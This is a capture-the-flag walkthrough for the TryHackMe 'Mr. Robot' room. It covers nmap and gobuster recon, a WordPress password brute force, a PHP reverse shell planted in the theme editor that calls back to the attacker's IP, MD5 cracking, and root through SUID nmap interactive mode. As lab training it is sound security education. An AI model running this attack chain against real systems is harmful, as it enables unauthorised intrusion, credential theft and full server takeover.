# Mr. Robot CTF (Difficulty: Medium)

> **Room Link:** https://tryhackme.com/room/mrrobot  
> **Platform:** TryHackMe  
> **OS:** Linux  
> **Objective:** Find 3 hidden keys/flags scattered across the machine  

---

## Room Overview / Description

Inspired by the hit TV series *Mr. Robot*, this room drops you into a vulnerable Linux web server styled after the fictional Evil Corp infrastructure. There are no hand-holds — you will need to enumerate, exploit, and escalate your way through three progressively harder keys.

**What you will learn:**
- Web enumeration with Nmap and Gobuster
- Leveraging `robots.txt` disclosures
- WordPress credential brute-forcing with WPScan/Hydra
- Uploading a PHP reverse shell via the WordPress theme editor
- Password hash cracking with John the Ripper
- Privilege escalation using a SUID binary (`nmap` interactive mode)

---

## Enumeration / Reconnaissance

### 1. Nmap — Port & Service Scan

Always start with a thorough Nmap scan to understand the attack surface.

```bash
nmap -sC -sV -oN nmap_initial.txt MACHINE_IP
```

**Flag breakdown:**
- `-sC` — Run default scripts (version detection, common checks)
- `-sV` — Detect service versions
- `-oN` — Save output to a file for reference later

**Expected output (trimmed):**

```text
PORT    STATE  SERVICE  VERSION
22/tcp  closed ssh
80/tcp  open   http     Apache httpd
443/tcp open   ssl/http Apache httpd
```

> **Note:** SSH is closed, so our path in will be through the web server. Both HTTP and HTTPS are running.

---

### 2. Web Enumeration — robots.txt

Before running a directory scanner, always check `robots.txt` manually. Developers frequently forget it exposes sensitive paths.

```bash
curl http://MACHINE_IP/robots.txt
```

**Output:**

```text
User-agent: *
fsocity.dic
key-1-of-3.txt
```

Two immediate wins:

| File | Purpose |
|------|---------|
| `key-1-of-3.txt` | **Flag 1** — readable directly |
| `fsocity.dic` | A wordlist we will use for brute-forcing |

Retrieve both:

```bash
curl http://MACHINE_IP/key-1-of-3.txt
curl -O http://MACHINE_IP/fsocity.dic
```

> 🚩 **Key 1 found!** Note it down.

---

### 3. Directory Enumeration — Gobuster

Now enumerate hidden directories to map the full application.

```bash
gobuster dir \
  -u http://MACHINE_IP \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
  -t 50 \
  -o gobuster_results.txt
```

**Key findings:**

```text
/wp-login         (Status: 200)
/wp-admin         (Status: 302)
/wp-content       (Status: 301)
/readme           (Status: 200)
/sitemap          (Status: 200)
/license          (Status: 200)
```

The site is running **WordPress** — a very common target because it has many documented attack vectors.

---

### 4. Identifying a WordPress Username

Before brute-forcing the login, we need a valid username. WordPress helpfully confirms whether a username exists with a different error message.

Try the username `elliot` on `http://MACHINE_IP/wp-login.php` with a random password. If it responds *"ERROR: The password you entered for the username elliot is incorrect"*, the username is valid.

Alternatively, use WPScan:

```bash
wpscan --url http://MACHINE_IP --enumerate u
```

> **Result:** Username `elliot` is confirmed valid (a nod to the show's protagonist).

---

## Gaining Initial Access / Foothold

### 5. Brute-Forcing WordPress Login

We have:
- **Username:** `elliot`
- **Wordlist:** `fsocity.dic` (downloaded earlier)

The wordlist contains duplicates, so clean it first to speed up the attack:

```bash
sort -u fsocity.dic > fsocity_clean.dic
wc -l fsocity_clean.dic   # Should drop from ~858k to ~11k lines
```

Now brute-force with WPScan:

```bash
wpscan --url http://MACHINE_IP \
  --username elliot \
  --passwords fsocity_clean.dic \
  --max-threads 50
```

> ⏱️ **This will take a few minutes.** The reduced wordlist makes it manageable.

**Result:** Password found — `ER28-0652`

Log into the WordPress dashboard at `http://MACHINE_IP/wp-login.php`.

---

### 6. Uploading a PHP Reverse Shell via Theme Editor

Once inside the WordPress admin panel, we can achieve Remote Code Execution by editing a theme file and injecting a PHP reverse shell.

**Steps:**

1. Navigate to **Appearance → Theme Editor**
2. Select the **404.php** template from the right-hand file list
3. Replace the entire file contents with the [PentestMonkey PHP reverse shell](https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php)
4. Edit the two variables at the top of the shell:

```php
$ip   = 'YOUR_TUN0_IP';   // Your TryHackMe VPN IP (ip a show tun0)
$port = 4444;             // Port you will listen on
```

5. Click **Update File**

**On your attacking machine, start a Netcat listener:**

```bash
nc -lvnp 4444
```

**Trigger the reverse shell by visiting the 404 page:**

```bash
curl http://MACHINE_IP/wp-content/themes/twentyfifteen/404.php
```

> ✅ You should receive a shell as the `daemon` user.

---

### 7. Upgrading to a Stable TTY Shell

Raw Netcat shells are unstable. Upgrade immediately:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

Then background the shell with `Ctrl+Z` and run:

```bash
stty raw -echo; fg
```

Press Enter twice. You now have a fully interactive shell with tab-completion and proper signal handling.

---

## Privilege Escalation

### 8. Lateral Movement — robot User

Navigate to the `robot` user's home directory:

```bash
cd /home/robot
ls -la
```

**Output:**

```text
-r-------- 1 robot robot   33 Nov 13  2015 key-2-of-3.txt
-rw-r--r-- 1 robot robot   39 Nov 13  2015 password.raw-md5
```

Key 2 is only readable by `robot`. But we can read the password file:

```bash
cat /home/robot/password.raw-md5
```

**Output:**

```text
robot:c3fcd3d76192e4007dfb496cca67e13b
```

This is an MD5 hash. Crack it with John the Ripper:

```bash
john --format=raw-md5 \
     --wordlist=/usr/share/wordlists/rockyou.txt \
     password.raw-md5
```

Or use hashcat offline:

```bash
hashcat -m 0 c3fcd3d76192e4007dfb496cca67e13b /usr/share/wordlists/rockyou.txt
```

**Cracked password:** `abcdefghijklmnopqrstuvwxyz`

Switch to the `robot` user:

```bash
su robot
# Enter password: abcdefghijklmnopqrstuvwxyz
```

Now read Key 2:

```bash
cat /home/robot/key-2-of-3.txt
```

> 🚩 **Key 2 found!**

---

### 9. Escalating to Root — SUID nmap

Search for binaries with the SUID bit set. SUID binaries run as their owner (often root) regardless of who executes them:

```bash
find / -perm -u=s -type f 2>/dev/null
```

**Interesting result:**

```text
/usr/local/bin/nmap
```

Check the nmap version:

```bash
nmap --version
```

Older versions of nmap (2.02–5.21) include an **interactive mode** that can spawn a shell. The installed version here qualifies.

> ⚠️ **This technique only works on nmap versions ≤ 5.21. Modern nmap removed interactive mode.**

```bash
nmap --interactive
```

Inside the nmap interactive prompt:

```text
nmap> !sh
```

This drops you into a root shell because nmap is running as root via SUID.

Verify:

```bash
whoami
# root
id
# uid=0(root) gid=1002(robot) groups=1002(robot)
```

---

## Post-Exploitation / Finding Flags

### 10. Reading Key 3

```bash
cat /root/key-3-of-3.txt
```

> 🚩 **Key 3 found!**

While you're here, feel free to explore `/root` for additional context:

```bash
ls -la /root
cat /root/.bash_history
```

---

## Flags / Answers

| Flag | Location | How to Obtain |
|------|----------|---------------|
| **Key 1** | `http://MACHINE_IP/key-1-of-3.txt` | Discovered via `robots.txt`, fetched with curl |
| **Key 2** | `/home/robot/key-2-of-3.txt` | MD5 hash cracked → switched to `robot` user |
| **Key 3** | `/root/key-3-of-3.txt` | Privilege escalated to root via SUID nmap |

> *(Actual flag values intentionally omitted — part of the challenge!)*

---

## Learning Outcomes / Key Takeaways

This room is an excellent introduction to a realistic, chained attack path. Here's what to take away:

1. **Always check `robots.txt`** — It is meant to guide search engines, not protect secrets. Developers routinely leave sensitive paths there.

2. **Wordlist hygiene matters** — Deduplicating `fsocity.dic` cut over 800,000 lines from the attack, dramatically reducing brute-force time.

3. **WordPress is a major attack surface** — The theme/plugin editor giving RCE is a well-known and frequently exploited path when admin credentials are obtained.

4. **Shell stabilisation is a real skill** — Learning to upgrade from a raw Netcat shell to a proper TTY is essential for productive post-exploitation work.

5. **SUID binaries are critical escalation vectors** — Running `find / -perm -u=s -type f` should be second nature in any privilege escalation checklist.

6. **Password reuse and weak hashes** — The `robot` user's MD5-hashed password using the full alphabet sequence is a reminder that hash strength and password quality both matter.

---

## Room Completed! 🎉

Congratulations on pwning the Mr. Robot CTF. You've walked through a complete attack chain:

```
Web Recon → robots.txt Disclosure → WordPress Brute-Force
→ RCE via Theme Editor → Hash Cracking → SUID Escalation → Root
```

This mirrors many real-world penetration testing scenarios, making it excellent preparation for certifications like CEH, eJPT, or OSCP.
